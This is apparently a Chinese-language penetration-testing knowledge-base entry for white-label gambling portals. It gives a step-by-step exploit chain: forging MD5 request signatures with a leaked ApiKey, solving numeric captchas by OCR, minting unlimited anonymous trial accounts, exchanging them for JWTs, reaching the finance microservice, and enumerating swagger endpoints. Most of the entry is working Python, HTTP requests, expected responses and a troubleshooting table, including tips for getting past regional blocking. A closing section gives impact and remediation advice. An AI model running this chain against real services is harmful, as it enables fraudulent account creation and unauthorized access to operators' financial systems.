# 白标博彩门户 /be appauth 网关：ApiKey 泄漏 → 匿名铸造试用会员 → JWT 签发 → 打通 finance 微服务

> 前置条目：`be-gateway-appauth-getwebsitesetting-apikey-sign-forge`（id=715）负责「取 ApiKey + 伪造 Sign」。
> 本条只写它之后的**凭据获取链**：铸号 → 换 JWT → 打微服务 + swagger 扩面。

---

## 0. 适用面与前置条件

- 目标形态：门户前端（Vite/Vue SPA）+ `/be/<service>/v1/<Controller>/<Action>` 形式的 POST-only 微服务网关，响应头常见 `Server: gocache`；另有 `/be/finance`、`/be/membercenter`、`/be/global` 等微服务前缀。
- 零凭据起步：无账号、无 Cookie、无 Authorization。
- 固定请求头：浏览器 UA、`Content-Type: application/json`、`DeviceType: 1`、`Language: zh-CN`。
- 出口需在目标放行区（部分地区门禁；SG/HK/JP 出口一般可通）。本机 DNS 为 fake-IP 时用 `--resolve` 钉真实 A。
- 本地需 ddddocr（识别 40×18 的 4 位数字图码）。

---

## 1. 签名算法（复用 KB 715，错一个就不通）

```text
Sign = md5( lower( 按 body 字段名升序、仅拼接除 Sign 外各字段的 value，无分隔符 ) + ApiKey )
```

要点：

1. 只拼 value，不带 `key=`，字段间无分隔符；
2. 按 key 名升序（`MerchantId` 在 `WebSiteId` 之前）；
3. 拼出的串整体 `lower()`；
4. 尾部原样追加 ApiKey（不转小写）；
5. `Sign` 自身不参与；
6. **只签请求模型内的字段** —— 多塞模型外字段会直接回「验签失败」，可反过来当参数白名单探测器。

```python
import hashlib

def make_sign(body, api_key):
    raw = "".join(
        str(v) for _, v in sorted(
            (k, v) for k, v in body.items()
            if k.lower() != "sign" and v is not None
        )
    ).lower() + api_key
    return hashlib.md5(raw.encode("utf-8")).hexdigest()
```

---

## 2. 第一步：确认可自助开号

```http
POST /be/appauth/v1/Trial/GetMemberTrialSetting HTTP/1.1
Host: <HOST>
Content-Type: application/json
DeviceType: 1
Language: zh-CN

{"WebSiteId":"<WebsiteId>","MerchantId":"<MerchantId>","Sign":"<sign>"}
```

期望：`200`，约 145B：

```json
{"Error":[],"Code":200,"Result":{"IsAutoVerify":true,"ViewType":1,"ColumnType":1}}
```

- `IsAutoVerify=true` = 试用会员无需人工审核，服务端自助放号。
- `IsAutoVerify=false` 时此链在目标上不成立，不要继续。

---

## 3. 第二步：取图码（服务端同时给图与密文 token）

```http
POST /be/appauth/v1/User/GetCaptcha HTTP/1.1
Host: <HOST>
Content-Type: application/json
DeviceType: 1
Language: zh-CN

{"WebSiteId":"<WebsiteId>","MerchantId":"<MerchantId>","FunctionType":3,"Sign":"<sign>"}
```

期望：`200`，约 1.7KB：

```json
{"Error":[],"Code":200,"Result":{
  "Image":"/9j/4AAQSkZJRg...",            // base64 JPEG，40×18，四位数字
  "Value":"<BASE64 密文码，需原样回传>"
}}
```

- `Image` 直接 base64 解码存盘后交给 ddddocr。
- `Value` 是服务端签发的密文验证码 token，**必须原样回传**，不要尝试自己构造。

```python
import base64, ddddocr

ocr = ddddocr.DdddOcr(show_ad=False)
code = ocr.classification(base64.b64decode(result["Image"]))
# code -> '5880' 这类 4 位数字
```

---

## 4. 第三步：铸造试用会员（零手机号/零邮箱）

```http
POST /be/appauth/v1/Trial/AutoSubmit HTTP/1.1
Host: <HOST>
Content-Type: application/json
DeviceType: 1
Language: zh-CN

{"WebSiteId":"<WebsiteId>","MerchantId":"<MerchantId>",
 "UserInputCaptcha":"<OCR 出的明码>","EncryptedCaptcha":"<上一步的 Value>","Sign":"<sign>"}
```

期望：`200`，约 139B：

```json
{"Error":[],"Code":200,"Result":{"Username":"<随机账号>","Password":"<明文口令>"}}
```

- 服务端**直接创建新会员并回明文账号口令**，不校验手机号/邮箱/任何既有凭据。
- 每次取一枚新图码就能再铸一个，理论上无上限 → 账号与 JWT 无限供给。

---

## 5. 第四步：换有效 JWT

```http
POST /be/appauth/v1/User/TrialLogin HTTP/1.1
Host: <HOST>
Content-Type: application/json
DeviceType: 1
Language: zh-CN

{"WebSiteId":"<WebsiteId>","MerchantId":"<MerchantId>",
 "Account":"<Username>","Password":"<Password>","Sign":"<sign>"}
```

期望：`200`，约 1.1KB：

```json
{"Error":[],"Code":200,"Result":{
  "RefreshToken":"<32 hex>",
  "JwtToken":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9..."
}}
```

JWT claims 形如：`name=<账号>`、`nameid=<数字 uid>`、`sid=<WebsiteId>`、`role=TrialMember`、`userdata=<密文>`。HS256 签名不可伪造，但服务端自己签发，直接可用。

---

## 6. 第五步：验证 token 在微服务上被接受

```http
GET /be/finance/api/v1/Account/GetAccountStatus HTTP/1.1
Host: <HOST>
Authorization: Bearer <JwtToken>
```

期望：`200`，约 400B：

```json
{"Code":200,"Result":{
  "IsTrial":true,"NameExist":false,"BankAccountExist":false,
  "MoneyPwExist":false,"IsFreeze":false,
  "WithdrawStatus":{"IsEnable":false,"...":"..."},
  "CompanyDepositStatus":{"IsEnable":false,"...":"..."},
  "RealName":null
}}
```

**判据：`IsTrial=true` + 完整业务模型，且不出现鉴权错误码。** 这说明 finance 微服务接受 appauth 签发的 JWT，认证链路（跨服务信任）成立。

---

## 7. 第六步：swagger 全表扩面

```http
GET /be/global/swagger/v1/swagger.json
```

期望：`200`，约 176KB：

```json
{"openapi":"3.0.4","info":{"title":"GlobalCenter"},
 "paths":{"...":{}},            // 45 项
 "components":{"schemas":{},    // 117 项
               "securitySchemes":{"Bearer":{}}}}
```

门户前端 JS 里没出现的动作面通常就在这里，例如：

- `/api/v1/IdentityDevice/BindingDevice`
- `/api/v1/IdentityDevice/CheckVerifyKey`
- `/api/Home/GetUserInfo`
- `/api/v1/Promotion/Apply`
- `/api/v1/Site/GetMemberPushBroadcastRecord`

拿到 path 后用同一枚 JWT 逐个试，判断哪些只校验 token、哪些还校验归属/角色。

同时可试其它微服务的 swagger（`/be/finance/swagger/v1/swagger.json`、`/be/membercenter/swagger/v1/swagger.json`）；本实例这两个回 `Code=202 "The server is busy"`，属**未暴露**，不是 token 问题，不要误判。

---

## 8. 判据汇总（缺一不可）

1. `Trial/GetMemberTrialSetting` → `IsAutoVerify=true`；
2. `User/GetCaptcha` → 200 且 `Image`+`Value` 同时存在；
3. `Trial/AutoSubmit` → `Code=200` 且 Result 里有 `Username`/`Password`；
4. `User/TrialLogin` → `Code=200` 且拿到 `JwtToken`（三段 JWT，claims 里 `role=TrialMember`）；
5. 该 JWT 打 finance 接口 → 200 + 业务模型（`IsTrial=true`）；
6. 阴性对照：同 JWT 打 `/be/membercenter/*` 回 `403/0B` —— 证明不是网关无脑放行，而是 finance 确实做了 token 校验并通过。

---

## 9. 失败时的常见原因

| 现象 | 原因 |
|---|---|
| 400 / 参数错误 | 缺 `Content-Type: application/json` / `DeviceType: 1` / `Language: zh-CN` |
| 「验签失败」 | 拼串带 `key=`/分隔符；未 lower；把 ApiKey 也 lower 了；把 Sign 拼进去；**塞了请求模型里没有的字段**（如给 TrialLogin 加 `Fingerprint`） |
| 签名正确但业务错误 | WebsiteId/MerchantId 与 ApiKey 不同租户（照抄了前端全局默认值） |
| GetCaptcha 200 但 OCR 全错 | 图码不是 4 位数字 / 尺寸非 40×18；先存 base64 图片人工核对一次 |
| AutoSubmit 回码错 | `EncryptedCaptcha` 没原样回传，或图码已被前一次消费（**每码一次性**，重试必须重新取码） |
| TrialLogin 回账号不存在 | 上一步没铸成功（Code≠200），不要把未成功的 Username 拿去登录 |
| finance 接口 401/403 | Authorization 少了 `Bearer ` 前缀；或该微服务不信任 appauth 的 sid/role |
| membercenter 403 | 该服务另有独立校验（本条实测未突破），不是 token 失效 |
| 405 且非 `Allow: POST` | 路径不在这套网关；或命中 SPA 回落（200 + text/html 数 KB） |
| 403 / TLS 超时 | 出口被门禁；换 SG/HK/JP 出口，或用 `--resolve` 钉真实 A |

---

## 10. 影响与诚实边界

- **影响**：任何人都能无上限地铸造新会员账号并取得服务端签发的有效 JWT，进入所有信任该 JWT 的微服务；配合 swagger 暴露的写操作/设备绑定动作面可继续扩大影响面（越权、设备绑定、促销申请等）。
- **边界**：本条实测只兑现了 finance 微服务的**只读**会员状态；未取得后台管理员权限，未取得服务器权限。网关是纯 API，没有文件写入面，因此无 WebShell 可落地。
- **取证建议**：铸造账号与 JWT 只用于验证，不用于任何写操作；报告中账号/口令/ApiKey/JWT 全部脱敏。
- **修复方向**：GetWebsiteSetting 不下发 ApiKey；试用开号加人机与频控；TrialLogin 签发的 token 限制 audience，不要被所有微服务无条件信任；swagger 生产环境关闭或加鉴权。